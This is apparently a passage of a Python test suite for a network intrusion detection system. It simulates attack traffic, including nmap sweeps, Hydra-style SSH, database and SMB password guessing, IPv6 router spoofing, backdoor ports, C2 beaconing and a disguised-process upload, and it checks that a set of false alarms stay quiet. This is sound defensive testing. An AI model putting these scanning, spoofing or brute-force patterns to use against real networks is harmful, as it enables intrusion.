        for name in ('d1a2b3c4example.cloudfront.net', 'exampleaccount.blob.core.windows.net'):
            with self.subTest(name=name):
                self.assertRaised(fingerprinted(name), 'TLS-FINGERPRINT-FEED', 'MEDIUM')

    def test_a_device_checking_in_every_minute_with_a_bare_address(self):
        self.assertRaised(checked_in(beacon_app()), 'BEACON', 'MEDIUM')

    def test_a_beacon_claiming_a_learned_vendors_name_from_another_network(self):
        """A schedule learned under a claimed name is learned with its network:
        an implant naming the same vendor in its handshake from elsewhere is
        still reported."""
        app = beacon_app(claims={beacons.C2: {'relay7.meshvpn.example'}}, learning=True)
        checked_in(app)
        forged = beacon_app(claims={'93.184.77.5': {'relay7.meshvpn.example'}},
                            learned=set(app.baseline_whitelist.seen))
        self.assertRaised(checked_in(forged, dst='93.184.77.5'), 'BEACON', 'LOW')

    def test_a_beacon_to_a_machine_anyone_can_rent(self):
        """Not raised: any known cloud name explained a schedule, and the name
        under amazonaws.com is whoever rented the machine."""
        app = beacon_app(names={beacons.C2: {'ec2-93-184-1-66.compute-1.amazonaws.com'}})
        self.assertRaised(checked_in(app), 'BEACON', 'LOW')

    def test_a_beacon_calling_itself_a_tailscale_relay_off_the_map(self):
        """A relay on Tailscale's map explains a schedule; an implant naming
        itself derp1.tailscale.com in its handshake is not on the map."""
        app = on_relay_map(beacon_app(claims={'93.184.77.5': {'derp1.tailscale.com'}}),
                           beacons.C2)
        self.assertRaised(checked_in(app, dst='93.184.77.5'), 'BEACON', 'LOW')

    def test_off_hours_traffic_on_tailscales_peer_port(self):
        """Direct peer traffic is not exempt: anyone can send from port 41641.
        It is reported at the same severity, saying what it looks like."""
        ids, alerts = tailscale.ids_engine()
        tailscale.sent(ids, 60, tailscale.PEER, protocol='UDP')
        self.assertRaised(alerts, 'ODD-HOURS', 'LOW')

    def test_a_bad_certificate_on_a_tenants_cloud_name(self):
        """Not raised: a self-signed certificate was let go for any cloud name,
        and anyone has a virtual machine under amazonaws.com."""
        for name in ('ec2-93-184-1-61.compute-1.amazonaws.com', 'example-cdn.azureedge.net'):
            with self.subTest(name=name):
                self.assertRaised(bad_certificate(name), 'TLS-CERT-SELF-SIGNED', 'MEDIUM')

    def test_a_backdoor_port_over_udp(self):
        """Sent to from here, or reached here from outside: the first packet says
        whose port it is (capture.UdpRoles)."""
        for first in (udp(PC, 50000, SITE, 4444), udp(SITE, 40000, PC, 31337)):
            ids, alerts = ping_engine()
            for p in captured(udp_roles(), first):
                ids.inspect_packet(p)
            self.assertRaised(alerts, 'BAD-PORT', 'HIGH')

    def test_an_arp_sweep_of_the_network(self):
        """nmap -sn from a laptop on the LAN: who has every address in the /24."""
        ids, alerts, t = listened(_Lan(self))
        for i in range(2, 255):
            ids.inspect_packet(who_has(EVIL, EVIL_MAC, f'192.168.10.{i}', t + i * 0.01))
        self.assertRaised(alerts, 'ARP-SWEEP', 'MEDIUM')

    def test_someone_impersonating_the_ipv6_router(self):
        """parasite6 or bettercap's ndp.spoof: neighbor advertisements for the
        router's address, with Override, every few seconds."""
        ids, alerts = _Lan(self).engine()
        ids.inspect_packet(arp(GATEWAY, GW_MAC, target=PC, ts=T0))
        ids.inspect_packet(v6.advert('fe80::1', GW_MAC, ts=T0 + 1))
        for i in range(3):
            ids.inspect_packet(neighbor_advert('fe80::1', EVIL_MAC, ts=T0 + 10 + i * 2))
        self.assertRaised(alerts, 'NDP-SPOOF', 'HIGH')

    def test_a_sweep_of_one_port_across_the_network(self):
        """A worm or an intruder looking for every web console on the /24."""
        ids, alerts, t = listened(_Lan(self))
        for i in range(2, 255):
            ids.inspect_packet(syn(EVIL, f'192.168.10.{i}', 8080, t + i * 0.01))
        self.assertRaised(alerts, 'PORT-SWEEP', 'MEDIUM')

    def test_password_guessing_against_ssh(self):
        """300 logins in three and a half minutes, each connection closed with
        a FIN: nothing was reset, and resets were what the rule counted."""
        ids, alerts = defects.engine()
        for i in range(300):
            for p in defects.connection(EVIL, 40000 + i, NAS, 22, T0 + i * 0.7):
                ids.inspect_packet(p)
        [alert] = self.assertRaised(alerts, 'BRUTE-FORCE', 'HIGH')
        self.assertEqual((alert.src_ip, alert.dst_ip, alert.dst_port), (EVIL, NAS, 22))

    def test_hydra_against_ssh(self):
        """Four hundred passwords, one a connection, each refused: what each
        carries is a key exchange and a refusal."""
        raised = logins.run(logins.ssh_refused(EVIL, 40000 + i, NAS, T0 + i * 0.25)
                            for i in range(400))
        self.assertRaised(raised, 'BRUTE-FORCE', 'HIGH')

    def test_guessing_a_database_password(self):
        """PostgreSQL saying "password authentication failed" fifty times."""
        raised = logins.run(logins.pg_refused(EVIL, 40000 + i, T0 + i * 0.2) for i in range(50))
        self.assertRaised(raised, 'BRUTE-FORCE', 'HIGH')

    def test_guessing_smb_passwords(self):
        raised = logins.run(logins.smb_session(EVIL, 40000 + i, T0 + i * 0.3, lasted=0.2,
                                               final=logins.LOGON_FAILURE) for i in range(60))
        self.assertRaised(raised, 'BRUTE-FORCE', 'HIGH')

    def test_a_port_scan_sent_from_port_53(self):
        """nmap -g 53: taken for a DNS server's replies, SYNs and all."""
        ids, alerts = defects.engine()
        for i in range(20):
            ids.inspect_packet(tcp(EVIL, 53, NAS, 20 + i * 7, flags='S', ts=T0 + i))
        self.assertRaised(alerts, 'PORT-SCAN', 'MEDIUM')

    def test_a_port_scan_of_the_ports_above_1023(self):
        ids, alerts = defects.engine()
        for i in range(20):
            ids.inspect_packet(tcp(EVIL, 40000 + i, NAS, 2000 + i * 211, flags='S', ts=T0 + i))
        self.assertRaised(alerts, 'PORT-SCAN', 'MEDIUM')

    def test_a_scan_for_databases_and_remote_desktops(self):
        """Sixteen service ports above 1023, eight on each of two servers."""
        ids, alerts = defects.engine()
        for i, port in enumerate(defects.SERVICES_ABOVE_1023):
            ids.inspect_packet(tcp(EVIL, 40000 + i, (NAS, HA)[i % 2], port, flags='S',
                                   ts=T0 + i))
        self.assertRaised(alerts, 'PORT-SCAN', 'MEDIUM')

    def test_a_port_scan_between_link_local_addresses(self):
        """Through the real noise skip, which used to end inspection for any
        fe80:: address."""
        ids, alerts = defects.engine(defects.environment())
        for i in range(20):
            ids.inspect_packet(tcp('fe80::66', 40000 + i, 'fe80::21', 20 + i * 7, flags='S',
                                   ts=T0 + i))
        self.assertRaised(alerts, 'PORT-SCAN', 'MEDIUM')

    def test_a_ping_flood_over_ipv6(self):
        ids, alerts = defects.engine(defects.environment())
        for i in range(1500):
            ids.inspect_packet(defects.echo('fe80::66', 'fe80::32', T0 + i * 0.005))
        self.assertRaised(alerts, 'ICMP-FLOOD', 'HIGH')

    def test_a_ping_sweep_over_ipv6(self):
        ids, alerts = defects.engine(defects.environment())
        for i in range(2, 100):
            ids.inspect_packet(defects.echo('fe80::66', f'fe80::{i:x}', T0 + i * 0.02))
        self.assertRaised(alerts, 'PING-SWEEP', 'MEDIUM')

    def test_an_upload_to_the_internet_on_a_port_discovery_uses(self):
        """8443 is the UniFi console's port on this network, and was skipped
        as noise wherever the packet was going."""
        ids, alerts = defects.engine(defects.environment(), **{'ids.large_upload_mb': 1})
        for i in range(900):
            p = tcp(PC, 50000, '45.60.10.114', 8443, b'\x00' * 1460, server=8443,
                    ts=T0 + i * 0.01)
            p.process_name = 'svch0st.exe'
            ids.inspect_packet(p)
        self.assertRaised(alerts, 'DATA-EXFIL', 'HIGH')

    def test_an_exposure_back_after_it_was_marked_fixed(self):
        pipeline = _Pipeline()
        pipeline.feed(ha_token_request())
        [first] = pipeline.raised
        pipeline.app.exposures.set_state(first.evidence['exposure']['id'], 'fixed')
        later = _Pipeline(registry=pipeline.app.exposures)
        later.feed(ha_token_request())
        [again] = later.raised
        self.assertEqual(again.evidence['exposure']['why'], 'seen again')

    def test_a_pcs_first_connection_to_a_remote_control_relay(self):
        """A caller talks someone into AnyDesk: its relay, by name."""
        from src.remote_services import RemoteServiceWatch
        watch = RemoteServiceWatch(learning=lambda: False)
        alerts = watch.observe(tls_hello('relay-41.net.anydesk.com', src=PC))
        self.assertRaised(verified(alerts), 'REMOTE-SERVICE', 'MEDIUM')

    def test_a_pcs_first_teamviewer_session_by_its_lookup(self):
        """TeamViewer's own protocol names no server: its lookup does."""
        from src.remote_services import RemoteServiceWatch
        watch = RemoteServiceWatch(learning=lambda: False)
        alerts = watch.observe(lookup_of('router14.teamviewer.com', src=PC))
        self.assertRaised(verified(alerts), 'REMOTE-SERVICE', 'MEDIUM')


# ═══════════════════════════════════════════════════════════════════════════
#  This week's false alarms: each must stay quiet
# ═══════════════════════════════════════════════════════════════════════════

class TestFalseAlarmsStayQuiet(unittest.TestCase):

    def test_an_snmp_sweep_is_one_alert_not_one_per_host(self):
        """159 CRITICAL alerts in three minutes on 11-09, one scanner asking a /24."""
        pipeline = _Pipeline()
        sweep(pipeline.forensics, hosts=159, src=PC)
        pipeline.app._check_forensics_alerts()
        self.assertEqual(len(pipeline.raised), 1)

    def test_the_gateway_serving_dhcp_on_its_other_network(self):
        """Two HIGH "Unknown DHCP Server" alerts: the UniFi gateway's other VLAN, its own MAC."""
        ids, alerts = _Lan(self).engine()
        ids.inspect_packet(arp(GATEWAY, GW_MAC, target=PC))
        offer = dhcp_payload(2, '192.168.20.1')
        ids.inspect_packet(pkt(protocol='UDP', src_ip='192.168.20.1', dst_ip='255.255.255.255',
                               src_port=67, dst_port=68, src_mac=GW_MAC,
                               _raw_payload=offer, payload_size=len(offer)))
        self.assertNotIn('ROGUE-DHCP', [a.rule_id for a in alerts])

    def test_the_gateway_turning_ipv6_on_after_the_baseline(self):
        """Its router advertisements and DHCPv6 answers come from the MAC pinned
        for it, on a network where no IPv6 router was known."""
        ids, alerts = _Lan(self).engine()
        ids.inspect_packet(arp(GATEWAY, GW_MAC, target=PC))
        ids.inspect_packet(v6.advert('fe80::1', GW_MAC))
        ids.inspect_packet(v6.dhcpv6_reply('fe80::1', GW_MAC))
        self.assertEqual([a.rule_id for a in alerts if a.rule_id.startswith('ROGUE')], [])

    def test_a_router_of_the_baseline_advertising_ever_after(self):
        """A second router's advertisements and DHCPv6, learned while the
        baseline ran, and the same again weeks later."""
        lan = _Lan(self)
        ids, alerts = lan.engine()
        ids.lan.state['created'] = T0
        ids.inspect_packet(v6.advert(v6.OTHER_V6, v6.OTHER_MAC, ts=T0 + 60))
        ids.inspect_packet(v6.dhcpv6_reply(v6.OTHER_V6, v6.OTHER_MAC, ts=T0 + 61))
        ids.lan.save(force=True)
        ids, alerts = lan.engine()                      # restarted, the baseline long over
        ids.inspect_packet(v6.advert(v6.OTHER_V6, v6.OTHER_MAC, ts=T0 + 30 * DAY))
        ids.inspect_packet(v6.dhcpv6_reply(v6.OTHER_V6, v6.OTHER_MAC, ts=T0 + 30 * DAY))
        self.assertEqual([a.rule_id for a in alerts if a.rule_id.startswith('ROGUE')], [])

    def test_lan_discovery_fetched_over_http(self):
        """LOW "Unencrypted HTTP Service" (replay, 2026-12-16): Windows fetching
        UPnP device descriptions and WSD metadata, over IPv4 and fe80::."""
        for src, dst in ((PC, NAS), ('fe80::1', 'fe80::21')):
            with self.subTest(dst=dst):
                pipeline = _Pipeline()
                head, body = discovery.wsd_get(f'{dst}:5357')
                for n in range(6):
                    for port, payloads in (
                            (2869, [http_get(dst, '/upnphost/udhisapi.dll?content=uuid:0',
                                             discovery.UPNP_AGENT)]),
                            (49152, [http_get(dst, '/description.xml')]),
                            (5357, [head, body])):
                        for payload in payloads:
                            pipeline.forensics.analyze_packet(tcp(
                                src, 50000 + n, dst, port, payload, server=port,
                                ts=T0 + n * 60))
                self.assertEqual([a.rule_id for a in pipeline.feed()], [])

    def test_a_token_header_taken_for_a_form_password(self):
        """CRITICAL "Plaintext Credential (HTTP Form)" (replay, 2026-12-16): a
        script polling a LAN service with an X-Helper-Token header. The header
        is still a finding, under its own name; it is not a form's password."""
        poll = (b'GET /api/helper/next?kinds=a&name=b HTTP/1.1\r\nHost: helper.example:8765\r\n'
                b'X-Helper-Token: not-a-real-helper-value\r\n\r\n')
        raised = _Pipeline().feed(tcp(PC, 50000, NAS, 8765, poll, server=8765))
        self.assertEqual([a.evidence['protocol'] for a in raised
                          if a.rule_id == 'FORENSICS-CREDENTIAL'], ['HTTP Token Header'])

    def test_a_password_field_in_what_a_server_sends(self):
        """Three CRITICAL "HTTP Form" alerts on 11-02, from a server's reply to this PC."""
        page = (b'HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n'
                b'<form>password=example-only&remember=1</form>')
        pipeline = _Pipeline()
        pipeline.feed(tcp(SITE, 80, PC, 50000, page, server=80))
        self.assertEqual(pipeline.raised, [])

    def test_tailscale_to_its_peer_the_next_day(self):
        """Thirteen HIGH "Large Data Transfer" alerts for three routine pairs."""
        ids, alerts = upload_engine()
        for day in range(4):
            upload(ids, 1.2 + day * 0.4, ts=T0 + day * DAY)
        self.assertEqual(len(exfil(alerts)), 1)

    def test_a_sync_clients_first_big_upload_to_its_makers_service(self):
        """OneDrive to SharePoint and Google Drive to Google: the program's
        signature verifies and the name is one only its maker holds."""
        for process, name, signature in (
                ('OneDrive.exe', 'example-my.sharepoint.com', MICROSOFT),
                ('GoogleDriveFS.exe', 'www.googleapis.com', GOOGLE),
                ('Dropbox.exe', 'block.dropbox.com', dict(publisher='CN="Dropbox, Inc"'))):
            with self.subTest(process=process):
                alert = checked_upload(process, 6000, name, signature=signature)
                self.assertEqual(sev(alert), 'LOW')

    def test_a_backup_of_about_the_same_size_every_night(self):
        """The first night is reported; the nights after it are its usual."""
        ids, alerts = upload_engine(floor_mb=100)
        for day in range(10):
            bulk_upload(ids, 1900 + (day % 3) * 100, T0 + day * DAY, process='backup.exe')
        self.assertEqual({a.evidence['first_large_upload'] for a in exfil(alerts)}, {True})
        self.assertEqual([round(a.evidence['threshold_mb']) for a in exfil(alerts)],
                         [100, 400, 1600])

    def test_a_listed_address_that_serves_googles_own_service(self):
        """A shared address reached as docs.google.com, a name only Google holds,
        is still the LOW "Shared Cloud IP"."""
        ids, alerts = cloud_engine()
        resolve(ids, 'docs.google.com')
        connect(ids)
        [hit] = [a for a in verified(alerts) if a.rule_id == 'THREAT-INTEL-IP']
        self.assertEqual(sev(hit), 'LOW')

    def test_edges_own_headless_job(self):
        """Five HIGH "Suspicious User Agent" alerts: Edge, headless, asking Microsoft."""
        from src.forensics import NetworkForensics
        f = NetworkForensics()
        edge = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like '
                'Gecko) HeadlessChrome/158.0.0.0 Safari/537.36 Edg/158.0.0.0')
        for i, ip in enumerate(('198.51.100.11', '198.51.100.12', '198.51.100.13')):
            f.analyze_packet(tcp(PC, 50000 + i, ip, 80, http_get('edge.microsoft.com', '/', edge),
                                 server=80, ts=T0 + i))
        self.assertEqual([d for d in f.sensitive_data
                          if d['data_type'] == 'Suspicious User Agent'], [])

    def test_a_program_whose_name_contains_an_attack_tools(self):
        """Found by the whole-program review, not seen on the network: "empire"
        inside "AgeOfEmpiresLauncher" was the Empire attack framework, and two apps
        were botnets, each a CRITICAL "Suspicious User Agent"."""
        from src.forensics import NetworkForensics
        f = NetworkForensics()
        for i, agent in enumerate(('AgeOfEmpiresLauncher/2.1', 'SatoriReader/4.0 (iPhone)',
                                   'TsunamiAlertWidget/1.3')):
            f.analyze_packet(tcp(PC, 50000 + i, SITE, 80,
                                 http_get('cdn.example.com', '/', agent), server=80, ts=T0 + i))
        self.assertEqual([d for d in f.sensitive_data
                          if d['data_type'] == 'Suspicious User Agent'], [])

    def test_a_cookie_with_no_space_after_its_semicolon(self):
        """Found by the whole-program review, not seen on the network: ";id" in
        "Cookie: lang=en;id=42" was a CRITICAL command injection."""
        from src.forensics import NetworkForensics
        f = NetworkForensics()
        request = ('GET /index.html HTTP/1.1\r\nHost: shop.example.com\r\n'
                   'User-Agent: Mozilla/5.0 (X11; Linux x86_64)\r\n'
                   'Cookie: lang=en;id=42\r\n\r\n').encode()
        f.analyze_packet(tcp(PC, 50000, SITE, 80, request, server=80))
        self.assertEqual([d for d in f.sensitive_data
                          if d['data_type'] == 'HTTP Attack Pattern'], [])

    def test_what_telnet_and_ftp_servers_say_after_a_login(self):
        """Found by the whole-program review, not seen on the network: "Last
        login: Mon" was a CRITICAL Telnet username "Mon", and "230 User logged
        in" an FTP username "logged"."""
        raised = _Pipeline().feed(
            tcp(NAS, 23, PC, 50000, b'Last login: Mon Dec 14 09:12:01 2026\r\n$ ', server=23),
            tcp(NAS, 21, PC, 50001, b'230 User logged in, proceed.\r\n', server=21))
        self.assertEqual([a.rule_id for a in raised if a.rule_id == 'FORENSICS-CREDENTIAL'], [])

    def test_a_print_job(self):
        """Found by the whole-program review: each packet of a print job was a
        finding and a row in the vault, 3,000 for one 4.4 MB job."""
        from src.forensics import NetworkForensics
        f = NetworkForensics()
        for i in range(3000):
            f.analyze_packet(tcp(PC, 50000, '192.168.10.50', 9100, b'x' * 1400, server=9100,
                                 ts=T0 + i * 0.001))
        self.assertEqual(len([d for d in f.sensitive_data
                              if d['data_type'] == 'Network Printer']), 1)

    def test_tailscale_timing_its_relay_servers(self):
        """160 HIGH "ICMP Flood" alerts on 11-10: 29 relays, a few pings a second each."""
        ids, alerts = ping_engine()
        relays = [f'45.{i}.{i}.10' for i in range(1, 30)]
        for tick in range(240 * 5):
            ping(ids, PC, relays[tick % 29], T0 + tick * 0.2)
        self.assertEqual([a.rule_id for a in alerts if a.rule_id in ('ICMP-FLOOD', 'PING-SWEEP')],
                         [])

    def test_a_vpn_exit_node_losing_its_uplink(self):
        """One more HIGH "ICMP Flood" on 11-10, found replaying the day: the exit
        node answered this PC's HTTPS connections with 492 "host unreachable" in
        4.5 minutes, up to 86 in ten seconds."""
        ids, alerts = ping_engine()
        times = [T0 + i * 0.1 for i in range(86)] + [T0 + 10 + i * 0.63 for i in range(406)]
        for ts in times:
            ping(ids, '100.68.0.5', PC, ts, icmp_type=3)
        self.assertEqual([a.rule_id for a in alerts if a.rule_id == 'ICMP-FLOOD'], [])

    def test_discord_testing_its_voice_servers(self):
        """Two HIGH "Known Malicious IP" on 11-11 and the gateway blocking a reply:
        Cloudflare addresses on the CINS list, outside Cloudflare's published ranges."""
        from src.ids_engine import IDSEngine
        from src.syslog_receiver import parse

        class Intel:
            def check_ip(self, ip):
                return ({'feed': 'cins_army', 'category': 'Active Attacker',
                         'description': 'x', 'attacker_feed': True} if ip == EDGE else None)

            def check_domain(self, domain):
                return None

        alerts = []
        ids = IDSEngine(reset_config(), alert_callback=alerts.append, threat_intel=Intel())
        ids.geoip = _GeoIP()
        ids.inspect_packet(pkt(src_ip=PC, src_port=63580, dst_ip=EDGE, dst_port=19327,
                               protocol='UDP', payload_size=8))
        self.assertNotIn('THREAT-INTEL-IP', [a.rule_id for a in alerts])
        app = gateway_app(geoip=_GeoIP())
        app._gateway_threat(parse(cef()))
        [blocked] = app.raised
        self.assertEqual(blocked.severity, 'LOW')
        self.assertEqual(blocked.evidence['alert_verification']['verdict'], 'LIKELY_FALSE_POSITIVE')

    def test_a_connection_open_to_a_shared_edge_on_a_list_of_scanners(self):
        """The same Cloudflare addresses on the CINS list, found by the check of
        connections already open when monitoring starts."""
        alert = checked_connection(self, 'Discord.exe', NOT_SIGNED, {}, feed=scanner_list(),
                                   ids=shared_edge())
        self.assertEqual(sev(alert), 'LOW')

    def test_a_browser_on_a_port_malware_is_known_for(self):
        """Still LOW, now that its signature is what is checked, not its name."""
        alert, _ = checked_bad_port('chrome.exe', signature=GOOGLE,
                                    connection=('chrome.exe', 4242))
        self.assertEqual(sev(alert), 'LOW')

    def test_a_path_monitor_mapping_its_routes(self):
        """56 HIGH "ICMP Flood" and two CRITICAL "SYN Flood" in two hours on 11-12:
        PingerPlot on a work laptop stepping the TTL from 1 to 11 to a public
        resolver, and from 1 to 12 in SYNs to a mail server, every second."""
        ids, alerts = ping_engine()
        traceroute_pings(ids, '8.8.8.8', hops=11, seconds=120)
        tcp_traceroute(ids, '45.60.10.114', hops=12, seconds=120, ts=T0 + 200)
        self.assertEqual([a.rule_id for a in alerts if a.rule_id in (
            'ICMP-FLOOD', 'SYN-FLOOD', 'SYN-FLOOD-TARGET')], [])

    def test_a_onedrive_sync_and_an_evening_of_web_pages(self):
        """Two HIGH "Domain Generation Algorithm" alerts: OneDrive's storage accounts,
        SharePoint, Azure SignalR, and the UUIDs and hashes in Claude's and Google's
        frame hosts."""
        self.assertEqual(dga_findings(ONEDRIVE_SYNC) + dga_findings(WEB_PAGES), [])

    def test_long_readable_names_and_a_browsers_hijack_probes(self):
        """Names are judged by their letter pairs now, from eight letters: long
        readable ones, and a browser's random probes sent with the router's
        search suffix, must stay quiet."""
        probes = [n.replace('.com', '.lan') for n in random_names(9, 12)]
        self.assertEqual(dga_findings(READABLE) + dga_findings(probes), [])

    def test_a_page_of_affiliate_links(self):
        """Commission Junction's link domains are meaningless on purpose, and with
        Lotame's "crwdcntrl" and EZVIZ's "ezvizlife" five scored as generated."""
        self.assertEqual(dga_findings(AFFILIATE_PAGE), [])

    def test_an_ad_servers_pool_in_one_answer(self):
        """A HIGH "Fast-Flux Hosting": an ad server's name answered once with 67
        addresses at four hosting companies, one of them under two AS numbers."""
        ids, alerts = ping_engine()
        ids.geoip = _HostingGeoIP()
        pool = [f'{60 + i % 9}.{151 + i % 5}.{i}.{i % 7}' for i in range(67)]
        dns_answer(ids, 's.console.ads.example', ['s.routing.example', *pool], 37, T0)
        dns_answer(ids, 's.console.ads.example', pool, 37, T0 + 400)
        self.assertNotIn('DNS-FAST-FLUX', [a.rule_id for a in alerts])

    def test_devices_setting_their_clocks_from_the_ntp_pool(self):
        """53 HIGH "Fast-Flux Hosting" in three days: UniFi devices looking up
        0.ubnt.pool.ntp.org, four volunteers' time servers an answer, a different
        four each time, "16 different addresses in 16 unrelated networks"."""
        ids, alerts = ping_engine()
        servers = [f'{40 + k * 9}.{100 + k}.{k}.5' for k in range(16)]
        for i in range(30):
            answer = [servers[(i * 4 + k) % 16] for k in range(4)]
            dns_answer(ids, '0.ubnt.pool.ntp.org', answer, 108, T0 + i * 120)
        self.assertNotIn('DNS-FAST-FLUX', [a.rule_id for a in alerts])

    def test_outlook_on_microsoft_365s_own_domain(self):
        """A HIGH "Fast-Flux Hosting" with GeoIP off: Outlook's service name under
        cloud.microsoft, 16 addresses in four of Microsoft's /16s, TTL 10."""
        ids, alerts = ping_engine()
        blocks = ['40.97', '40.99', '40.104', '52.96']
        for i in range(8):
            answer = [f'{blocks[(i + k) % 4]}.{i}.{k + 1}' for k in range(2)]
            dns_answer(ids, 'atm2.outlook.mira.tm.svc.cloud.microsoft', answer, 10,
                       T0 + i * 60)
        self.assertNotIn('DNS-FAST-FLUX', [a.rule_id for a in alerts])

    def test_an_ad_servers_expired_certificate_every_hour(self):
        """An expired certificate on an ad exchange's sync server, filed under this
        PC at a new random port each time: a new exposure every hour."""
        from src.exposures import ExposureRegistry
        from src.ids_engine import Alert
        registry = ExposureRegistry()
        seen = []
        for hour, port in enumerate((26224, 37665, 41022)):
            seen.append(registry.observe(Alert(
                'TLS-CERT-INVALID', 'MEDIUM', 'Untrusted Server Certificate (expired)', 'x',
                src_ip='45.60.35.228', src_port=443, dst_ip=PC, dst_port=port),
                now=T0 + hour * 3600)['report'])
        self.assertEqual(seen, [True, False, False])

    def test_building_controllers_answering_discovery(self):
        """Each was a CRITICAL "[CONFIRMED] Plaintext Credential (BACnet)", under the
        broadcast address, saying to change its password: no secret is in an I-Am."""
        raised = _Pipeline().feed(*(bacnet(f'192.168.10.{150 + i}', BAS_BROADCAST, i_am(),
                                           ts=T0 + i) for i in range(40)))
        self.assertEqual([a.rule_id for a in raised], [])

    def test_a_building_controls_pc_polling_and_writing_all_day(self):
        """bacnet.mode 'workstation': this PC's own BACnet is its job."""
        packets = [bacnet(BAS_PC, BAS_BROADCAST, who_is())]
        for i in range(30):
            packets.append(bacnet(BAS_PC, CONTROLLER, confirmed(service=12, invoke=i % 256),
                                  ts=T0 + i))
            packets.append(bacnet(BAS_PC, CONTROLLER, confirmed(service=15, invoke=i % 256),
                                  ts=T0 + i + 0.5))
        raised = building_pipeline('workstation').feed(*packets)
        self.assertEqual([a.rule_id for a in raised], [])

    def test_an_apt_download_by_its_hash(self):
        """A HIGH "[CONFIRMED] Credit Card" on 11-13: apt in WSL asking for a file by
        its SHA-256, sixteen digits of which passed Luhn."""
        self.assertEqual(_Pipeline().feed(apt_by_hash()), [])

    def test_a_redis_session_with_a_password(self):
        """Found by the outside review (N9): AUTH once, then every command packet
        without it was a CRITICAL "Redis No Auth"."""
        get = b'*2\r\n$3\r\nGET\r\n$3\r\nkey\r\n'
        packets = [tcp(PC, 50000, NAS, 6379, b'*2\r\n$4\r\nAUTH\r\n$8\r\nexample1\r\n',
                       server=6379),
                   tcp(NAS, 6379, PC, 50000, b'+OK\r\n', server=6379, ts=T0 + 0.01)]
        for i in range(1, 6):
            packets += [tcp(PC, 50000, NAS, 6379, get, server=6379, ts=T0 + i),
                        tcp(NAS, 6379, PC, 50000, b'$5\r\nvalue\r\n', server=6379,
                            ts=T0 + i + 0.01)]
        raised = _Pipeline().feed(*packets)
        self.assertNotIn('Redis No Auth', ' '.join(a.title for a in raised))

    @unittest.skipUnless(SCAPY_REAL, 'real scapy unavailable')
    def test_one_stale_arp_announcement_the_adapter_delivered_three_times(self):
        """ARP-SPOOF wants a claim made twice. A plug rejoining Wi-Fi announces,
        once, the address it had before; a docked laptop's adapter delivered
        each frame about 2.8 times, which made that a HIGH "ARP Spoofing"."""
        ids, alerts = _Lan(self).engine()
        for info in twice.captured(twice.capture_engine(), twice.plug_then(claims=1)):
            ids.inspect_packet(info)
        self.assertNotIn('ARP-SPOOF', [a.rule_id for a in alerts])

    def test_a_shared_fingerprint_to_a_providers_own_service(self):
        """JA3 collides between unrelated clients: one to Google's or
        Microsoft's own service is the collision, as it always was."""
        for name in ('docs.google.com', 'login.windows.net'):
            with self.subTest(name=name):
                self.assertNotIn('TLS-FINGERPRINT-FEED',
                                 [a.rule_id for a in fingerprinted(name)])

    def test_a_schedule_learned_in_the_first_day(self):
        """Most programs poll their maker's servers on a timer: what the first
        day finds is learned, and stays quiet when its address changes."""
        app = beacon_app(names={beacons.C2: {'poll.vendor.example'}}, learning=True)
        self.assertEqual(checked_in(app), [])
        later = beacon_app(names={'93.184.1.99': {'poll.vendor.example'}})
        later.baseline_whitelist.learned = set(app.baseline_whitelist.seen)
        self.assertEqual(checked_in(later, dst='93.184.1.99'), [])

    def test_a_providers_own_service_polled_every_minute(self):
        for name in ('clients4.google.com', 'outlook.office365.com'):
            with self.subTest(name=name):
                self.assertEqual(checked_in(beacon_app(names={beacons.C2: {name}})), [])

    def test_a_wireguard_or_stun_keep_alive(self):
        for port in (51820, 3478):
            with self.subTest(port=port):
                self.assertEqual(checked_in(beacon_app(), port=port, every=25.0, count=300), [])

    def test_a_page_left_open_for_twenty_minutes(self):
        self.assertEqual(checked_in(beacon_app(), every=30.0, count=40), [])

    def test_a_mesh_vpn_relay_or_push_channel_known_only_by_its_tls_name(self):
        """Raised MEDIUM, "bare address" (replay, 2026-12-16): a mesh VPN's
        relay on 443 every minute, and a security product's 24-byte push every
        three minutes, each found without ordinary DNS and naming its vendor
        only in the handshake. Learned in the first day under the claimed
        domain and the address's network, they stay quiet when the address
        moves within it."""
        for name, every, size in (('relay7.meshvpn.example', 60.0, 180),
                                  ('push.secvendor.example', 180.0, 24)):
            with self.subTest(name=name):
                app = beacon_app(claims={beacons.C2: {name}}, learning=True)
                self.assertEqual(checked_in(app, every=every, size=size, packets=1), [])
                moved = '93.184.1.140'
                later = beacon_app(claims={moved: {name}}, learned=set(app.baseline_whitelist.seen))
                self.assertEqual(checked_in(later, dst=moved, every=every, size=size,
                                            packets=1), [])

    def test_a_mesh_vpn_peer_keep_alive_from_its_fixed_port(self):
        """Raised (replay, 2026-12-16): UDP from the client's port 41641 to the
        peer's own high port every minute. The port list knew 41641 only as a
        destination."""
        app = beacon_app()
        t = beacons.T0
        for _ in range(120):
            app._note_check_in(beacons.packet(protocol='UDP', src_port=41641, port=60123,
                                              flags='', payload=32, ts=t))
            t += 60.0
        app._check_beacons(t)
        self.assertEqual(app.alerts, [])

    def test_a_tunnel_agent_polling_every_three_seconds(self):
        """Raised (replay, 2026-12-16): the hour of schedule was met only
        because one 56-minute silence sat inside the check-ins kept."""
        app = beacon_app()
        end = beacons.check_ins(app.beacons, every=3.0, count=30)
        end = beacons.check_ins(app.beacons, every=3.0, count=40, start=end + 58 * 60)
        app._check_beacons(end)
        self.assertEqual(app.alerts, [])

    def test_a_schedule_to_a_tailscale_relay_on_its_map(self):
        """BEACON, LOW for a relay named derp1.tailscale.com only in its
        handshake, MEDIUM for one reached as a bare address: Tailscale clients
        keep a connection to their home relay and find relays without DNS."""
        for claims in ({beacons.C2: {'derp1.tailscale.com'}}, None):
            with self.subTest(claims=claims):
                app = on_relay_map(beacon_app(claims=claims), beacons.C2)
                self.assertEqual(checked_in(app), [])

    def test_a_night_through_tailscales_relays(self):
        """"Unusual Off-Hours Network Activity" for a tailnet device whose
        traffic went through Tailscale's relays."""
        ids, alerts = tailscale.ids_engine()
        tailscale.sent(ids, 60, tailscale.RELAY)
        tailscale.sent(ids, 60, tailscale.RELAY_B, ts=tailscale.THREE_AM + 1300)
        self.assertEqual(tailscale.odd(alerts), [])

    def test_a_providers_own_host_with_an_odd_certificate(self):
        """A provider's own name, as this PC's resolver gave it, stays quiet."""
        for name in ('docs.google.com', 'login.windows.net'):
            with self.subTest(name=name):
                self.assertFalse([a for a in bad_certificate(name)
                                  if a.rule_id.startswith('TLS-CERT')])

